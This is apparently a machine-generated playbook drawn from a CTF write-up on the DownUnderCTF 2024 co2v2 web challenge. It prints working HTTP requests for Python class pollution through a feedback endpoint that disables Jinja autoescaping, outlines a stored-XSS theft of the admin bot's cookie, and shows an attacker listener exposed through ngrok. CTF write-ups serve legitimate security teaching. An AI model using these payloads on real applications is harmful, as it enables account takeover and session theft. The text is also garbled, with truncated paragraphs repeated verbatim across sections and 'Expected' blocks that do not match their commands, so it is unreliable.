# co2v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D31994B19C7F7CBC`
> Repository: siunam321/CTF-Writeups
> Original path: DownUnderCTF-2024/web/co2v2/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/co2v2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** DownUnderCTF 2024
**Difficulty:** 

## Description

Solved by: @siunam 59 solves / 222 points Author: @n00b.master. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Concept

Solved by: @siunam 59 solves / 222 points Author: @n00b.master. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆

## Objective

Reproduce the documented solution for co2v2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

python, file, docker

## Phases

### enumeration: Enumeration

Index page: In here, we can see that there's a button to report a problem on this page, and an admin will check out the page for any problems. Let's create a new account and login! After logging in, just like the "co2" challenge, we can go to the "Dashboard" page to create/read our new blog posts, "Profile" page to view our username, and "Feedback" page to submit feedback. In the previous "co2" challenge (Writeup here), there's a Python class pollution vulnerability in the POST /save_feedback ro

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2v2)-[2024.07.09|16:33:02(HKT)]
└> file co2v2.zip
co2v2.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2v2)-[2024.07.09|16:33:03(HKT)]
└> unzip co2v2.zip
Archive:  co2v2.zip
   creating: co2v2/
   creating: co2v2/src/
  inflating: co2v2/src/.flaskenv
  inflating: co2v2/src/Dockerfile
   creating: co2v2/src/feedback/
  inflating: co2v2/src/feedback/feedback_1718806693.txt
  inflating: co2v2/src/feedback/feedback_1718806613.txt
  inflating: co2v2/src/feedback/feedback_1718806654.txt
  inflating: co2v2/src/feedback/feedback_1718806573.txt
  inflating: co2v2/src/feedback/feedback_1718806611.txt
  inflating: co2v2/src/run.py
   creating: co2v2/src/app/
  inflating: co2v2/src/app/utils.py
   creating: co2v2/src/app/static/
   creating: co2v2/src/app/static/js/
  inflating: co2v2/src/app/static/js/submitFeedback.js
   creating: co2v2/src/app/templates/
  inflating: co2v2/src/app/templates/dashboard.html
  inflating: co2v2/src/app/templates/profile.html
  inflating: co2v2/src/app/templates/create_post.html
  inflating: co2v2/src/app/templates/blog.html
  inflating: co2v2/src/app/templates/register.html
  inflating: co2v2/src/app/templates/feedback.html
  inflating: co2v2/src/app/templates/index.html
  inflating: co2v2/src/app/templates/edit_blog.html
  inflating: co2v2/src/app/templates/base.html
  inflating: co2v2/src/app/templates/changelog.html
  inflating: co2v2/src/app/templates/update_user.html
  inflating: co2v2/src/app/templates/login.html
 extracting: co2v2/src/app/.env
  inflating: co2v2/src/app/models.py
  inflating: co2v2/src/app/config.py
  inflating: co2v2/src/app/__init__.py
  inflating: co2v2/src/app/routes.py
  inflating: co2v2/src/cookiejar
 extracting: co2v2/src/.env
  inflating: co2v2/src/requirements.txt
  inflating: co2v2/docker-compose.yml
```

**Expected:** from flask import request, url_for, jsonify, render_template, redirect, flash, g, current_app as app
from .utils import merge, save_feedback_to_disk, generate_random_string
[...]
# Not quite sure how many fields we want for this, lets just collect these bits now and increase them later. 
# Is it possible to dynamically add fields to this object based on the fields submitted by users?
class Feedback:
    def __init__(self):
        self.title = ""
        self.content = ""
        self.rating = ""
        self.referred = ""
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
[...]
import os
[...]
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["60 per minute"]
)
[...]
@app.route("/api/v1/report")
@limiter.limit("6 pe

### enumeration: Enumeration (command 2)

Index page: In here, we can see that there's a button to report a problem on this page, and an admin will check out the page for any problems. Let's create a new account and login! After logging in, just like the "co2" challenge, we can go to the "Dashboard" page to create/read our new blog posts, "Profile" page to view our username, and "Feedback" page to submit feedback. In the previous "co2" challenge (Writeup here), there's a Python class pollution vulnerability in the POST /save_feedback ro

Documented artifact:
[
  {
    "domain": "co2v2:1337",
    "name": "admin-cookie",
    "value": "<REDACTED_FLAG>",
    "httponly": false
  }
]

**Expected:** from flask import request, url_for, jsonify, render_template, redirect, flash, g, current_app as app
from .utils import merge, save_feedback_to_disk, generate_random_string
[...]
# Not quite sure how many fields we want for this, lets just collect these bits now and increase them later. 
# Is it possible to dynamically add fields to this object based on the fields submitted by users?
class Feedback:
    def __init__(self):
        self.title = ""
        self.content = ""
        self.rating = ""
        self.referred = ""
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
[...]
import os
[...]
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["60 per minute"]
)
[...]
@app.route("/api/v1/report")
@limiter.limit("6 pe

### enumeration: Enumeration (command 3)

Index page: In here, we can see that there's a button to report a problem on this page, and an admin will check out the page for any problems. Let's create a new account and login! After logging in, just like the "co2" challenge, we can go to the "Dashboard" page to create/read our new blog posts, "Profile" page to view our username, and "Feedback" page to submit feedback. In the previous "co2" challenge (Writeup here), there's a Python class pollution vulnerability in the POST /save_feedback ro

Documented artifact:
version: '3.3'

services:
  co2v2:
    container_name: co2v2
    build: src/
    links:
      - xssbot
    env_file:
      - './src/.env'
    ports:
      - "1337:1337"

  xssbot:
    image: ghcr.io/downunderctf/docker-vendor/xssbot:chrome
    privileged: true
    volumes:
      - ./src/cookiejar:/var/marvin/auth/cookiejar
    env_file:
      - './src/.env'

**Expected:** from flask import request, url_for, jsonify, render_template, redirect, flash, g, current_app as app
from .utils import merge, save_feedback_to_disk, generate_random_string
[...]
# Not quite sure how many fields we want for this, lets just collect these bits now and increase them later. 
# Is it possible to dynamically add fields to this object based on the fields submitted by users?
class Feedback:
    def __init__(self):
        self.title = ""
        self.content = ""
        self.rating = ""
        self.referred = ""
[...]
@app.route("/save_feedback", methods=["POST"])
@login_required
def save_feedback():
    data = json.loads(request.data)
    feedback = Feedback()
    # Because we want to dynamically grab the data and save it attributes we can merge it and it *should* create those attribs for the object.
    merge(data, feedback)
    save_feedback_to_disk(feedback)
    return jsonify({"success": "true"}), 200
...
from flask_limiter import Limiter
from flask_limiter.util import get_remote_address
[...]
import os
[...]
limiter = Limiter(
    app=app,
    key_func=get_remote_address,
    default_limits=["60 per minute"]
)
[...]
@app.route("/api/v1/report")
@limiter.limit("6 pe

### exploitation: Exploitation

Putting everything together, we can get the flag via: 1. Exploit Python class pollution to pollute TEMPLATES_ESCAPE_ALL = False, SECRET_NONCE = 'literally_anything', and RANDOM_COUNT = 0 via POST route /save_feedback 2. Update Jinja environment's autoescape attribute via POST route /admin/update-accepted-templates 3. Create a new blog post with XSS payload, and make it public 4. Report to admin 5. Get the flag! Let's do it! Python class pollution Update Jinja environment's autoescape attribute G

Documented artifact:
POST /save_feedback HTTP/2
Host: web-co2v2-bf232bafe3979c0d.2024.ductf.dev
Cookie: session=.eJwlzssNwjAMANBdcuZgx5_GLIPs2BFcW3pC7A6IAZ70Xu229jru7frcz7q02yPbtQUDuBAQ2cIhNeZin-aoPS20Wzh3FSzWDCjm6FwZPir77OghGT_i2JOQFGKA6BDQKU4EkTotS2aNTdl8MdbMZbWRbR6jfSPnUft_g-39Ad-_MBE.Zoz09Q.LpfMqtgQWdTNmul74tzeLx41pjU
Content-Length: 337
Content-Type: application/json

{
    "title":"literally_anything",
    "content":"literally_anything",
    "rating":"literally_anything",
    "referred":"literally_anything",
    "__init__":{
        "__globals__":{
            "TEMPLATES_ESCAPE_ALL": false,
            "SECRET_NONCE": "literally_anything",
            "RANDOM_COUNT": 0
        }
    }
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|17:58:29(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1c4f-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]

### exploitation: Exploitation (command 2)

Putting everything together, we can get the flag via: 1. Exploit Python class pollution to pollute TEMPLATES_ESCAPE_ALL = False, SECRET_NONCE = 'literally_anything', and RANDOM_COUNT = 0 via POST route /save_feedback 2. Update Jinja environment's autoescape attribute via POST route /admin/update-accepted-templates 3. Create a new blog post with XSS payload, and make it public 4. Report to admin 5. Get the flag! Let's do it! Python class pollution Update Jinja environment's autoescape attribute G

Documented artifact:
POST /admin/update-accepted-templates HTTP/2
Host: web-co2v2-bf232bafe3979c0d.2024.ductf.dev
Cookie: session=.eJwlzssNwjAMANBdcuZgx5_GLIPs2BFcW3pC7A6IAZ70Xu229jru7frcz7q02yPbtQUDuBAQ2cIhNeZin-aoPS20Wzh3FSzWDCjm6FwZPir77OghGT_i2JOQFGKA6BDQKU4EkTotS2aNTdl8MdbMZbWRbR6jfSPnUft_g-39Ad-_MBE.Zoz09Q.LpfMqtgQWdTNmul74tzeLx41pjU
Content-Type: application/json
Content-Length: 27

{
    "policy":"strict"
}

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|17:58:29(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1c4f-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]

### exploitation: Exploitation (command 3)

Putting everything together, we can get the flag via: 1. Exploit Python class pollution to pollute TEMPLATES_ESCAPE_ALL = False, SECRET_NONCE = 'literally_anything', and RANDOM_COUNT = 0 via POST route /save_feedback 2. Update Jinja environment's autoescape attribute via POST route /admin/update-accepted-templates 3. Create a new blog post with XSS payload, and make it public 4. Report to admin 5. Get the flag! Let's do it! Python class pollution Update Jinja environment's autoescape attribute G

```bash
┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2v2)-[2024.07.09|17:58:15(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/DownUnderCTF-2024/web/co2)-[2024.07.09|17:58:29(HKT)]
└> ngrok http 80
[...]
Forwarding                    https://1c4f-{REDACTED}.ngrok-free.app -> http://localhost:80
[...]

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `DownUnderCTF-2024/web/co2v2/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/DownUnderCTF-2024/web/co2v2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
